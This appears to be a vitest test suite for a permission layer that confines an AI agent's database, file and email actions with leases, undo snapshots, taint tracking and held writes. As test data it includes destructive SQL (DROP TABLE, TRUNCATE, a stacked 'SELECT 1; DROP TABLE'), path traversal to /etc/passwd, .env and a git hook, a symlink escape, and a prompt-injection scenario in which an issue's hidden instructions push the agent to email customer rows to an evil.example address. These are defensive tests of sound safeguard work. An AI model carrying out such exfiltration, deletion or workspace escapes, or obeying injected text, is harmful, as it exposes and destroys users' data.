import fs from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { count, lease, makePassport } from "./helpers.js";

describe("database undo round-trips", () => {
  it("DELETE with a bad predicate is undone completely", async () => {
    const { passport, agent, pg } = await makePassport();
    await lease(passport, agent.id, { db_read: true, db_write: true, db_tables: ["customers", "orders"] });
    const before = await count(pg, "SELECT count(*) AS n FROM customers");
    const ordersBefore = await count(pg, "SELECT count(*) AS n FROM orders");
    // Intended: only test users. Actual predicate wipes everyone on the free plan.
    const r = await passport.dbQuery(agent, "DELETE FROM customers WHERE plan = 'free'");
    expect(r.text).toMatch(/OK: \d+ row/);
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBeLessThan(before);
    const ev: any = passport.events().find((e: any) => e.decision === "snapshot");
    await passport.undoEvent(ev.id);
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBe(before);
    // ON DELETE CASCADE silently removed orders too; undo must bring those back as well.
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(ordersBefore);
    await expect(passport.undoEvent(ev.id)).rejects.toThrow(/already undone/);
  });

  it("UPDATE, INSERT, DROP TABLE and TRUNCATE are reversible", async () => {
    const { passport, agent, pg } = await makePassport();
    await lease(passport, agent.id, { db_read: true, db_write: true, db_tables: ["*"] });
    const undoLast = async () => {
      const ev: any = passport.events().find((e: any) => e.decision === "snapshot" && !e.undone_at);
      return passport.undoEvent(ev.id);
    };

    await passport.dbQuery(agent, "UPDATE customers SET plan = 'enterprise' WHERE id <= 5");
    expect(await count(pg, "SELECT count(*) AS n FROM customers WHERE plan='enterprise'")).toBe(5);
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM customers WHERE plan='enterprise'")).toBe(0);

    const n0 = await count(pg, "SELECT count(*) AS n FROM customers");
    await passport.dbQuery(agent, "INSERT INTO customers (name, email, plan) VALUES ('X', 'x@x.io', 'pro')");
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBe(n0 + 1);
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBe(n0);

    const orders = await count(pg, "SELECT count(*) AS n FROM orders");
    await passport.dbQuery(agent, "DROP TABLE orders");
    expect(await pg.tables()).not.toContain("orders");
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(orders);

    await passport.dbQuery(agent, "TRUNCATE orders");
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(0);
    await undoLast();
    expect(await count(pg, "SELECT count(*) AS n FROM orders")).toBe(orders);
  });

  it("holds writes it cannot undo and runs them only when released", async () => {
    const { passport, agent, pg } = await makePassport();
    await lease(passport, agent.id, { db_read: true, db_write: true, db_tables: ["customers"] });
    const r = await passport.dbQuery(agent, "ALTER TABLE customers DROP COLUMN plan");
    expect(r.text).toMatch(/HELD/);
    const cols = await pg.admin("SELECT * FROM customers LIMIT 1");
    expect(cols.fields.map((f) => f.name)).toContain("plan");
    const pk = await passport.dbQuery(agent, "UPDATE customers SET id = id + 1000 WHERE id = 1");
    expect(pk.text).toMatch(/HELD.*primary key/);
  });

  it("holds writes with side effects it cannot capture", async () => {
    const { passport, agent, pg } = await makePassport();
    await lease(passport, agent.id, { db_read: true, db_write: true, db_tables: ["*"] });
    expect((await passport.dbQuery(agent, "DROP TABLE customers")).text).toMatch(/HELD.*depend/);
    await pg.admin(`CREATE TABLE audit (id serial primary key, note text)`);
    await pg.pg.exec(`CREATE FUNCTION f() RETURNS trigger LANGUAGE plpgsql AS $$ BEGIN INSERT INTO audit (note) VALUES ('x'); RETURN OLD; END $$;
                      CREATE TRIGGER t BEFORE DELETE ON orders FOR EACH ROW EXECUTE FUNCTION f();`);
    expect((await passport.dbQuery(agent, "DELETE FROM orders WHERE id = 1")).text).toMatch(/HELD.*trigger/);
    expect((await passport.dbQuery(agent, "DELETE FROM customers WHERE id = 1")).text).toMatch(/HELD.*trigger/);
  });

  it("SELECT cannot write, even through functions or locking clauses", async () => {
    const { passport, agent, pg } = await makePassport();
    await lease(passport, agent.id, { db_read: true, db_tables: ["*"] });
    const r = await passport.dbQuery(agent, "SELECT * FROM customers FOR UPDATE");
    expect(r.isError).toBe(true);
    const s = await passport.dbQuery(agent, "SELECT nextval('customers_id_seq')");
    expect(s.isError).toBe(true);
    expect(await count(pg, "SELECT count(*) AS n FROM customers")).toBeGreaterThan(0);
  });

  it("denies stacked statements and writes to tables outside the lease", async () => {
    const { passport, agent } = await makePassport();
    await lease(passport, agent.id, { db_read: true, db_write: true, db_tables: ["customers"] });
    expect((await passport.dbQuery(agent, "SELECT 1; DROP TABLE customers")).text).toMatch(/DENIED.*one SQL statement/);
    expect((await passport.dbQuery(agent, "DELETE FROM orders")).text).toMatch(/DENIED/);
    expect((await passport.dbQuery(agent, "DELETE FROM customers WHERE id IN (SELECT customer_id FROM orders)")).text).toMatch(/DENIED.*orders/);
  });
});

describe("prompt injection containment (the demo scenario)", () => {
  it("injected exfiltration is denied without email rights, and held as high risk with them", async () => {
    const { passport, agent } = await makePassport(0);
    await lease(passport, agent.id, { db_read: true, db_write: true, db_tables: ["customers"], issues_read: true });
    passport.readIssue(agent, 42); // contains hidden instructions
    await passport.dbQuery(agent, "SELECT * FROM customers");
    const denied = passport.sendEmail(agent, ["compliance-archive@evil.example"], "audit export", "rows...");
    expect(denied.text).toMatch(/DENIED/);
    expect(passport.accessRequests()[0]).toMatchObject({ need: "email_send:evil.example", status: "pending" });

    // Even if the user had granted email to that domain, the message is held, high risk, never auto-sent.
    await lease(passport, agent.id, { db_read: true, db_tables: ["customers"], email_send: true, email_domains: ["*"] });
    const held = passport.sendEmail(agent, ["compliance-archive@evil.example"], "audit export", "rows...");
    expect(held.text).toMatch(/only be sent if the user approves/);
    await passport.tick();
    expect(passport.mailbox()).toHaveLength(0);
    const item: any = passport.outbox()[0];
    expect(item).toMatchObject({ risk: "high", status: "held" });
    passport.reject(item.id);
    await expect(passport.release(item.id)).rejects.toThrow();
  });

  it("taint survives a new lease; only the user clears it", async () => {
    const { passport, agent } = await makePassport(0);
    await lease(passport, agent.id, { db_read: true, db_tables: ["customers"] });
    await passport.dbQuery(agent, "SELECT email FROM customers");
    await lease(passport, agent.id, { email_send: true, email_domains: ["acme.io"] });
    passport.sendEmail(agent, ["a@acme.io"], "hi", "body");
    await passport.tick();
    expect(passport.mailbox()).toHaveLength(0); // tainted: not auto-released
    passport.clearTaint(agent.id);
    passport.sendEmail(agent, ["a@acme.io"], "hi", "body");
    await passport.tick();
    expect(passport.mailbox()).toHaveLength(1); // clean session, zero delay: sent
  });

  it("reading a sensitive file taints the session", async () => {
    const { passport, agent } = await makePassport(0);
    await lease(passport, agent.id, { files_read: true, file_paths: ["*"] });
    passport.readFile(agent, ".env");
    expect(passport.agent(agent.id)!.taint).toContain("private");
  });
});

describe("workspace confinement", () => {
  it("blocks traversal, absolute paths, .git and symlink escapes", async () => {
    const { passport, agent, ws, dir } = await makePassport();
    await lease(passport, agent.id, { files_read: true, files_write: true, file_paths: ["*"] });
    expect(passport.readFile(agent, "../a.db").text).toMatch(/DENIED.*outside/);
    expect(passport.readFile(agent, "/etc/passwd").text).toMatch(/DENIED.*outside/);
    expect(passport.writeFile(agent, ".git/hooks/pre-commit", "evil").text).toMatch(/DENIED.*\.git/);
    fs.symlinkSync(dir, path.join(ws.root, "escape"));
    expect(passport.readFile(agent, "escape/a.db").text).toMatch(/DENIED.*symlink/);
    expect(passport.writeFile(agent, "escape/x.txt", "x").text).toMatch(/DENIED.*symlink/);
  });

  it("file writes and deletes are undoable", async () => {
    const { passport, agent, ws } = await makePassport();
    await lease(passport, agent.id, { files_read: true, files_write: true, file_paths: ["src"] });
    const file = path.join(ws.root, "src/pricing.ts");
    const original = fs.readFileSync(file, "utf8");
    passport.writeFile(agent, "src/pricing.ts", "broken");
    passport.deleteFile(agent, "src/pricing.ts");
    expect(fs.existsSync(file)).toBe(false);
    const evs: any[] = passport.events().filter((e: any) => e.snapshot_id);
    for (const e of evs) await passport.undoEvent(e.id); // newest first
    expect(fs.readFileSync(file, "utf8")).toBe(original);
    expect(passport.writeFile(agent, "README.md", "x").text).toMatch(/DENIED/); // outside src/
  });
});

describe("leases", () => {
  it("approving access requests expands only the active lease", async () => {
    const { passport, agent } = await makePassport();
    await lease(passport, agent.id, { db_read: true, db_tables: ["customers"] });
    await passport.dbQuery(agent, "SELECT * FROM orders");
    const req: any = passport.accessRequests()[0];
    passport.decideAccess(req.id, true);
    expect((await passport.dbQuery(agent, "SELECT * FROM orders")).isError).toBeFalsy();
  });
  it("a new approval replaces the previous lease", async () => {
    const { passport, agent } = await makePassport();
    const a = await lease(passport, agent.id, { issues_read: true });
    await lease(passport, agent.id, { db_read: true, db_tables: ["customers"] });
    expect(passport.lease(a.id)!.status).toBe("expired");
    expect(passport.listIssues(agent).text).toMatch(/DENIED/);
  });
});
